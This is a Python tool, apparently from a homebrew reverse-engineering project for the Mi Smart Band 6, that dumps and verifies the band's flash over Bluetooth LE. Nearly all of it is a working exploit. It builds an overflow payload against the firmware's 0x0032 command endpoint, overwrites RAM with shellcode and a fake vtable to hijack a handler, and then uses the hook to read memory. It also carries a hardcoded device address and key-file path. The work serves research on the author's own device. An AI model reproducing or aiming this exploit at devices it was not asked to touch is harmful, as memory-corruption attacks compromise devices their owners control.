#!/usr/bin/env python3
"""Live read-only QSPI dump through the 2021 0x0032 gate hook.

Stage-1 of the install plan.  The only RAM write is the same overflow span
that was already proven on 2026-12-02; it installs ``dump_shell.bin`` as the
fake gate at CH+0x120.  The shellcode reads the memory-mapped QSPI alias
(0x36000000 + offset) and sends ``"M6D1" + addr + data`` through the stock
response builder 0x516e0.  No flash write, no product-header write, no DFU,
no reboot.

Request frame (9 data bytes, fits one MTU-23 chunk):

    'M' '6' 'D' <addr u32 LE> <len u16 LE>   dump (len 0 = 1016 bytes)
    'M' '6' 'V' <addr u32 LE> <unused>       CRC-32 of the official image
    'M' '6' 'S' <six zeros>                  restore the real vtable

Stages:
    install   overflow + shellcode install + a 16-byte read probe
    read      read --addr/--length (hook must still be installed)
    header    read 0x0..0x2000 and parse the two Pp copies
    dump      read a range to --out (add --install to install first)
    verify    device CRC-32 of the 2,299,460-byte image at --addr
    restore   put the real vtable back and verify the real gate

Examples:
    python3 live_dump.py --stage install --no-auth --execute \
        --i-understand-ram-write
    python3 live_dump.py --stage header --no-auth --execute
    python3 live_dump.py --stage dump --no-auth --execute \
        --addr 0x400000 --length 0x2fe000 --out /tmp/opencode/stock-slot.bin
    python3 live_dump.py --stage verify --no-auth --execute \
        --addr 0x400000 --file /tmp/opencode/PANGU_L_1.0.6.20.fw
    python3 live_dump.py --stage restore --no-auth --execute
"""
from __future__ import annotations

import argparse
import asyncio
import hashlib
import json
import pathlib
import struct
import sys
import zlib

sys.path.insert(
    0, "/home/ordin/Documents/Default Project/miband6-open/tools/src")

from miband6lab.da1469x import parse_product_header  # noqa: E402
from miband6lab.ble import chunked  # noqa: E402
from miband6lab.ble.dfu_client import DfuClient  # noqa: E402

ADDR = "C1:0A:48:EE:DA:AB"
PATH = "/org/bluez/hci0/dev_C1_0A_48_EE_DA_AB"
# The band was re-paired with Zepp Life on 2026-12-03 and now advertises
# under this bonded identity instead of FF:F2:93:A3:A5:A3.  Both the address
# and BlueZ path follow the bond, so update them after another re-pair
# (`bluetoothctl devices Connected` or a scan for "Mi Smart Band 6").
KEY_FILE = pathlib.Path(
    "/home/ordin/Documents/Default Project/miband6-open/authkey.txt")
HERE = pathlib.Path(__file__).parent

ENDPOINT = 0x0032
BUF = 0x2005B84C
CH = 0x2005BAF4
CH_VT = CH + 0x120
FAKE_VT_OFF = 0x200
REAL_VT = 0x2000DC38
ENTRIES = [0x2000F100, 0x2000F130, 0x2000F1C0, 0x2000F1F0,
           0x2000F230, 0x2000F2D0, 0x2000F300, 0x2000F330]
COUNT = 162
FLASH_LIMIT = 0x0200_0000
MAX_CHUNK = 1016
IMAGE_SIZE = 0x0023_1644   # 2,299,460: the official .fw in slot B

U32 = struct.Struct("<I")


def frame(flags: int, value: int, seed: int, seq: int, total: int,
          endpoint: int, data: bytes) -> bytes:
    f = bytearray([3, flags, value, seed, seq])
    if flags & 1:
        f += struct.pack("<I", total)
        f += struct.pack("<H", endpoint)
    return bytes(f) + data


def split_frames(payload: bytes, value: int, seed: int, mtu: int
                 ) -> list[bytes]:
    out = []
    off = 0
    seq = 0
    cap_first = mtu - 3 - 11
    cap_cont = mtu - 3 - 5
    total = len(payload)
    while off < total:
        cap = cap_first if seq == 0 else cap_cont
        chunk = payload[off:off + cap]
        off += len(chunk)
        flags = 0x01 if seq == 0 else 0
        if off >= total:
            flags |= 0x06
        out.append(frame(flags, value, seed, seq, total, ENDPOINT, chunk))
        seq += 1
    return out


def cmd32_payload(count: int, span: bytes) -> bytes:
    p = bytearray([7])
    p += struct.pack("<I", 0x11111111)
    p += struct.pack("<I", 0x22222222)
    p += bytes([0x33])
    p += struct.pack("<I", 4)
    p += struct.pack("<HHH", 0x4444, 0x5555, 0x6666)
    p += struct.pack("<H", count)
    p += span
    return bytes(p)


def build_span(shell: bytes, fake_vt_off: int = FAKE_VT_OFF) -> bytes:
    """6*COUNT bytes written over BUF: shellcode, fake vtable, restored CH.

    ``fake_vt_off`` defaults to 0x200 (the proven read shell).  A larger
    shell may use 0x280; the span leaves 0x294..0x3cc for the CH restore,
    so the table must end before 0x294.
    """
    if len(shell) > fake_vt_off:
        raise ValueError(f"shellcode {len(shell)} bytes overlaps the vtable")
    if fake_vt_off < 0x200 or fake_vt_off + 8 > 0x294:
        raise ValueError("fake vtable must fit between the shell and CH data")
    b = bytearray(6 * COUNT)
    b[0:len(shell)] = shell

    # Fake table: [0] = gate entry, [4] = the real routine the response path
    # 0x518e8 calls after the handler (without it the link drops).
    struct.pack_into("<I", b, fake_vt_off, BUF | 1)
    struct.pack_into("<I", b, fake_vt_off + 4, 0x132E5)

    # Words between the end of BUF (BUF+0x294) and CH, measured on the live
    # band before the first exec.
    struct.pack_into("<I", b, 0x294, 0)
    struct.pack_into("<I", b, 0x298, 0x2000F2C0)
    struct.pack_into("<I", b, 0x29C, 0x2000F260)
    struct.pack_into("<I", b, 0x2A0, 0)
    struct.pack_into("<I", b, 0x2A4, 0)
    struct.pack_into("<I", b, 0x2A8, 1)              # CH+0x00
    for i, e in enumerate(ENTRIES):
        struct.pack_into("<I", b, 0x2AC + 4 * i, e)  # CH+0x04..+0x20
    struct.pack_into("<H", b, 0x3AC, 8)              # CH+0x104
    struct.pack_into("<I", b, 0x3B8, 0x2000DC48)     # CH+0x110
    struct.pack_into("<I", b, 0x3C0, 0x2000DD20)     # CH+0x118
    struct.pack_into("<I", b, 0x3C8, BUF + fake_vt_off)  # CH+0x120
    return bytes(b)


def request(addr: int, length: int) -> bytes:
    return b"M6D" + struct.pack("<IH", addr, length)


RESTORE = b"M6S" + bytes(6)


def verify_request(addr: int) -> bytes:
    return b"M6V" + struct.pack("<IH", addr, 0)


async def send_frames(client: DfuClient, frames: list[bytes]) -> bool:
    for i, fr in enumerate(frames):
        try:
            await client.client.write_gatt_char(
                chunked.UUID_CHUNKED_WRITE, fr, response=False)
        except Exception as exc:  # noqa: BLE001
            print(f"  write {i}/{len(frames)} failed: {exc}", flush=True)
            return False
        await asyncio.sleep(0.03)
    return True


def messages(frames: list[bytes]):
    return list(chunked.decode_frames(frames))


async def wait_for_body(client: DfuClient, predicate, timeout: float):
    loop = asyncio.get_running_loop()
    deadline = loop.time() + timeout
    seen = []
    while loop.time() < deadline:
        await asyncio.sleep(0.05)
        for tag, body in messages(list(client.frames)):
            seen.append((tag, body))
            if predicate(tag, body):
                return body
    return None


async def one_shot(client: DfuClient, payload: bytes, value: int,
                   seed: int, mtu: int) -> bool:
    frames = split_frames(payload, value, seed, mtu)
    if not await send_frames(client, frames):
        return False
    return True


async def read_chunk(client: DfuClient, addr: int, length: int, mtu: int,
                     timeout: float, retries: int) -> bytes | None:
    if addr >= FLASH_LIMIT:
        raise ValueError(f"address {addr:#x} is outside the 32 MiB part")
    if length > MAX_CHUNK:
        raise ValueError(f"chunk {length} exceeds {MAX_CHUNK}")
    for attempt in range(1, retries + 1):
        client.frames.clear()
        if not await one_shot(client, request(addr, length), 0, 0x31, mtu):
            return None

        def match(_tag, body, addr=addr, length=length):
            return (len(body) >= 8 and body[:4] == b"M6D1"
                    and U32.unpack_from(body, 4)[0] == addr
                    and len(body) == 8 + length)

        body = await wait_for_body(client, match, timeout)
        if body is not None:
            return body[8:]
        got = messages(list(client.frames))
        print(f"    chunk {addr:#08x}+{length}: timeout/attempt {attempt}, "
              f"{len(got)} messages", flush=True)
        for tag, body in got[:3]:
            print(f"      tag={tag[0]:02x}{tag[1]:02x} "
                  f"len={len(body)} head={body[:12].hex(' ')}", flush=True)
        await asyncio.sleep(0.3)
    return None


async def read_range(client: DfuClient, start: int, total: int, out_path:
                     pathlib.Path | None, chunk: int, mtu: int,
                     timeout: float, retries: int) -> bytes | None:
    if start + total > FLASH_LIMIT:
        raise ValueError("range runs past the end of the 32 MiB part")

    manifest_path = pathlib.Path(str(out_path) + ".chunks") if out_path else None
    done: dict[int, tuple[int, str]] = {}
    if manifest_path and manifest_path.exists():
        for line in manifest_path.read_text().splitlines():
            a, n, h = line.split()
            done[int(a, 0)] = (int(n), h)

    buf = bytearray(total)
    fh = None
    if out_path:
        out_path.parent.mkdir(parents=True, exist_ok=True)
        fh = open(out_path, "r+b" if out_path.exists() else "w+b")
        fh.truncate(total)

    pos = 0
    while pos < total:
        n = min(chunk, total - pos)
        addr = start + pos
        old = done.get(addr)
        if old and old[0] == n and fh:
            fh.seek(pos)
            data = fh.read(n)
            if data is not None and hashlib.sha1(data).hexdigest() == old[1]:
                buf[pos:pos + n] = data
                print(f"  {addr:#08x}+{n} already done", flush=True)
                pos += n
                continue

        data = await read_chunk(client, addr, n, mtu, timeout, retries)
        if data is None:
            print(f"ABORT at {addr:#08x}+{n}", flush=True)
            if fh:
                fh.flush()
                fh.close()
            return None
        buf[pos:pos + n] = data
        if fh:
            fh.seek(pos)
            fh.write(data)
            fh.flush()
        if manifest_path:
            with open(manifest_path, "a") as mf:
                mf.write(f"{addr:#x} {n} {hashlib.sha1(data).hexdigest()}\n")
        print(f"  {addr:#08x}+{n} ok", flush=True)
        pos += n

    if fh:
        fh.close()
    return bytes(buf)


def show_product_header(data: bytes) -> bool:
    ok = True
    for off in (0x0, 0x1000):
        ph = parse_product_header(data, off)
        if ph is None:
            print(f"  Pp @ {off:#x}: not found/invalid", flush=True)
            ok = False
            continue
        print(f"  Pp @ {off:#x}: active={ph.active_address:#x} "
              f"update={ph.update_address:#x} "
              f"burstA={ph.burstcmda:#010x} burstB={ph.burstcmdb:#010x} "
              f"crc={ph.crc_stored:#06x}/{ph.crc_calculated:#06x} "
              f"{'OK' if ph.crc_ok else 'BAD'}", flush=True)
        ok = ok and ph.crc_ok
    return ok


async def run(args) -> int:
    shell = (HERE / "dump_shell.bin").read_bytes()
    key = bytes.fromhex(KEY_FILE.read_text().strip().removeprefix("0x"))
    client = DfuClient(ADDR, key, mtu=args.mtu, timeout=30.0,
                       auth_mode="new", bluez_path=PATH)
    print(f"connect {ADDR} (mtu={args.mtu or 'auto'})", flush=True)
    await client.connect()
    mtu = client.mtu
    print(f"mtu in use: {mtu}", flush=True)
    try:
        if args.no_auth:
            print("skip auth (persisted session token)", flush=True)
        else:
            print("auth (new ECDH)", flush=True)
            try:
                await client.authenticate()
                print("auth OK", flush=True)
            except Exception as exc:  # noqa: BLE001
                print(f"auth failed: {exc}", flush=True)
                print("if the 2021 record is already burned, rerun with "
                      "--no-auth", flush=True)
                return 1
        client.frames.clear()

        if args.stage == "install":
            span = build_span(shell)
            p = cmd32_payload(COUNT, span)
            frames = split_frames(p, 0, 0x21, mtu)
            print(f"install: payload={len(p)} frames={len(frames)} "
                  f"shell={len(shell)} fake_vt={BUF + FAKE_VT_OFF:#x}",
                  flush=True)
            if not await send_frames(client, frames):
                print("LINK LOST during overflow", flush=True)
                return 1
            await asyncio.sleep(args.wait)
            got = messages(list(client.frames))
            print("overflow replies:", flush=True)
            for tag, body in got:
                print(f"  tag={tag[0]:02x}{tag[1]:02x} "
                      f"body={body.hex(' ')}", flush=True)
            if not any(body[:2] == b"\x08\x01" for _t, body in got):
                print("no 08 01 from the overflow; aborting", flush=True)
                return 1
            data = await read_chunk(client, 0x0, 16, mtu, args.timeout,
                                    args.retries)
            if data is None:
                print("install probe failed", flush=True)
                return 1
            print(f"install probe 0x0: {data.hex(' ')}", flush=True)
            print("hook installed; vtable stays fake until restore/reboot",
                  flush=True)
            return 0

        if args.stage == "read":
            data = await read_range(client, args.addr, args.length, None,
                                    args.chunk, mtu, args.timeout,
                                    args.retries)
            if data is None:
                print("read failed", flush=True)
                return 1
            print(f"read {args.addr:#x}+{len(data)}: "
                  f"{data[:128].hex(' ')}{' ...' if len(data) > 128 else ''}",
                  flush=True)
            return 0

        if args.stage == "header":
            data = await read_range(client, 0x0, 0x2000, None, MAX_CHUNK,
                                    mtu, args.timeout, args.retries)
            if data is None:
                print("header dump failed", flush=True)
                return 1
            out = pathlib.Path("/tmp/opencode/product-header-0x0-0x2000.bin")
            out.write_bytes(data)
            print(f"wrote {out}: {len(data)} bytes, "
                  f"sha256={hashlib.sha256(data).hexdigest()}", flush=True)
            return 0 if show_product_header(data) else 1

        if args.stage == "dump":
            if args.install:
                span = build_span(shell)
                p = cmd32_payload(COUNT, span)
                print(f"install before dump: payload={len(p)}", flush=True)
                if not await send_frames(
                        client, split_frames(p, 0, 0x21, mtu)):
                    print("LINK LOST during overflow", flush=True)
                    return 1
                await asyncio.sleep(args.wait)
                got = messages(list(client.frames))
                if not any(body[:2] == b"\x08\x01" for _t, body in got):
                    print("no 08 01 from the overflow; aborting", flush=True)
                    return 1
            out = pathlib.Path(args.out)
            data = await read_range(client, args.addr, args.length, out,
                                    args.chunk, mtu, args.timeout,
                                    args.retries)
            if data is None:
                print(f"dump aborted; partial data in {out}", flush=True)
                return 1
            print(f"wrote {out}: {len(data)} bytes, "
                  f"sha256={hashlib.sha256(data).hexdigest()}", flush=True)
            return 0

        if args.stage == "verify":
            client.frames.clear()
            if not await one_shot(client, verify_request(args.addr), 0,
                                  0x51, mtu):
                return 1

            def match(_tag, body, addr=args.addr):
                return (len(body) >= 12 and body[:4] == b"M6C1"
                        and U32.unpack_from(body, 4)[0] == addr)

            body = await wait_for_body(client, match, args.timeout)
            if body is None:
                print("no M6C1 reply", flush=True)
                for tag, msg in messages(list(client.frames))[:4]:
                    print(f"  tag={tag[0]:02x}{tag[1]:02x} "
                          f"len={len(msg)} {msg[:16].hex(' ')}", flush=True)
                return 1
            got = U32.unpack_from(body, 8)[0]
            print(f"device crc32 @ {args.addr:#x} + {IMAGE_SIZE:#x}: "
                  f"{got:#010x}", flush=True)
            if args.file:
                want = zlib.crc32(pathlib.Path(args.file).read_bytes()
                                  [:IMAGE_SIZE]) & 0xFFFFFFFF
                print(f"host crc32 of {args.file}: {want:#010x} "
                      f"{'MATCH' if want == got else 'DIFF'}", flush=True)
                return 0 if want == got else 1
            return 0

        if args.stage == "restore":
            if not await one_shot(client, RESTORE, 0, 0x41, mtu):
                return 1
            await asyncio.sleep(0.9)
            got = messages(list(client.frames))
            print("restore replies:", flush=True)
            for tag, body in got:
                print(f"  tag={tag[0]:02x}{tag[1]:02x} "
                      f"body={body.hex(' ')}", flush=True)
            client.frames.clear()
            ok = False
            for value in dict.fromkeys((args.probe_value, 0, 0x41)):
                if not await one_shot(client, b"\x01", value, 0x42, mtu):
                    return 1
                await asyncio.sleep(0.8)
                bodies = [b for _t, b in messages(list(client.frames))]
                client.frames.clear()
                print(f"probe value={value:#x}: "
                      f"{[b.hex(' ') for b in bodies]}", flush=True)
                if any(b[:2] == b"\x02\x01" for b in bodies):
                    ok = True
                    break
            print(f"real gate after restore: {'OPEN' if ok else 'SILENT'}",
                  flush=True)
            return 0 if ok else 1

        raise SystemExit(f"unknown stage {args.stage}")
    finally:
        await client.disconnect()
        print("disconnected", flush=True)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--stage", required=True,
                    choices=("install", "read", "header", "dump",
                             "verify", "restore"))
    ap.add_argument("--execute", action="store_true")
    ap.add_argument("--i-understand-ram-write", action="store_true",
                    help="required for install/dump --install")
    ap.add_argument("--no-auth", action="store_true")
    ap.add_argument("--mtu", type=int, default=23,
                    help="0 = negotiate, 23 = known-stable BlueZ default")
    ap.add_argument("--wait", type=float, default=0.9)
    ap.add_argument("--timeout", type=float, default=6.0)
    ap.add_argument("--retries", type=int, default=3)
    ap.add_argument("--chunk", type=int, default=MAX_CHUNK)
    ap.add_argument("--addr", type=lambda s: int(s, 0), default=0x2000)
    ap.add_argument("--length", type=lambda s: int(s, 0), default=0x1000)
    ap.add_argument("--out", default="/tmp/opencode/dump.bin")
    ap.add_argument("--file", help="host file to compare with --stage verify")
    ap.add_argument("--install", action="store_true",
                    help="install the shellcode before --stage dump")
    ap.add_argument("--probe-value", type=lambda s: int(s, 0), default=0)
    args = ap.parse_args()

    if not 0 < args.chunk <= MAX_CHUNK:
        print(f"--chunk must be 1..{MAX_CHUNK}")
        return 2
    if (args.stage in ("install", "dump") and not args.execute):
        print(f"dry run: stage {args.stage}; add --execute to run")
        return 0
    if args.stage == "install" and not args.i_understand_ram_write:
        print("refusing install without --i-understand-ram-write")
        return 2
    if args.stage == "dump" and args.install and not args.i_understand_ram_write:
        print("refusing dump --install without --i-understand-ram-write")
        return 2
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
